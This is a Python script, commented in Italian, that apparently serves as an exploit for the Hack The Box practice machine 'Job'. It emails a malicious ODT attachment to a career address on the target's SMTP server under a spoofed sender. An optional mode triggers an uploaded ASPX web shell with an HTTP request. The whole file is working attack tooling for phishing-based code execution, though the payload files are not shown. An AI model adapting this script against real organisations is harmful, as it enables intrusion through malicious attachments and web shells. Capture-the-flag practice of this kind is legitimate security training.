import argparse
import mimetypes
import os
import smtplib
from email.message import EmailMessage
from utils import badges
import requests


def AcquisisciArgomenti():
    parser = argparse.ArgumentParser(description="Exploit per la macchina Job HTB")

    parser.add_argument("-i", "--ip", required=True, type=str, help="indirizzo IP del target")
    parser.add_argument("-p", "--port", type=int, default=25, help="porta tel target")
    parser.add_argument("--iis",action="store_true",help="flag per attivare la shell IIS")

    return parser.parse_args()

# funzione per aprire il file ODT
def ApriFileODT(percorso_file="shell.odt"):
    # Controllo esplicito prima della open per avere un errore chiaro sul path mancante.
    if not os.path.isfile(percorso_file):
        raise FileNotFoundError(f"[X] File ODT non trovato: {percorso_file}")

    # Evita di esporre o trascinare directory del chiamante nell'header/metadata dell'allegato.
    nome_file = os.path.basename(percorso_file)

    # Lettura binaria obbligatoria: un .odt è un archivio ZIP, non testo.
    with open(percorso_file, "rb") as f:
        dati = f.read()

    # Rileva il MIME type dall'estensione per l'invio; se il sistema non lo conosce,
    # usa il tipo ODT ufficiale per non far fallire il parser lato ricevente.
    mime_type, _ = mimetypes.guess_type(nome_file)
    if mime_type:
        maintype, subtype = mime_type.split("/", 1)
    else:
        maintype, subtype = "application", "vnd.oasis.opendocument.text"

    return nome_file, dati, maintype, subtype

# funzione per attivare la shell nel sito
def Exploit(url):
    shell="shell.aspx"
    target=f"{url}/{shell}"
    # blocco di attivazione della shell
    try:
        badges.informazione("creazione richiesta...")
        richiesta=requests.get(url=target,timeout=10)
        if richiesta.status_code >=200 and richiesta.status_code<=299:
            badges.successo("attivazione shell avvenuta con successo")
            badges.informazione(f"codice risposta: {richiesta.status_code}")
        else:
            badges.errore("errore nella richiesta")
            badges.informazione(f"codice risposta: {richiesta.status_code}")

    except Exception as e:
        badges.errore(f"ERRORE EXPLOIT: {e}")

def main():
    argomenti = AcquisisciArgomenti()

    ip = argomenti.ip
    porta = argomenti.port
    shell_iis=argomenti.iis
    # mail a cui inviare i dati
    email = "career@job.local"

    # attivazione shell
    if shell_iis==True:
        # url con indirizzo ip
        url=f"http://{ip}"
        # attivazione della funzione Exploit
        Exploit(url=url)
    else:
        # parametri della mail
        badges.informazione("creazione del messaggio...")
        messaggio = EmailMessage()
        messaggio.set_content("email di test")
        messaggio["Subject"] = "oggetto test"
        messaggio["To"] = email
        messaggio["From"] = "alexshadow@job.htb"

        try:
            nome_file, dati, maintype, subtype = ApriFileODT()
            # file ODT allegato
            messaggio.add_attachment(
                dati,
                maintype=maintype,
                subtype=subtype,
                filename=nome_file,
            )
            badges.successo(f"messaggio creato con allegato: {nome_file}")
        except Exception as e:
            badges.errore(f"ERRORE LETTURA ALLEGATO: {e}")
            return

        try:
            badges.informazione("invio messaggio...")
            with smtplib.SMTP(ip, porta, timeout=20) as server:
                # attiva il debug per controllare i messaggi
                #server.set_debuglevel(1)
                server.send_message(messaggio)
                badges.successo("messaggio inviato correttamente")
        except Exception as e:
            badges.errore(f"ERRORE INVIO: {e}")

if __name__ == "__main__":
    main()
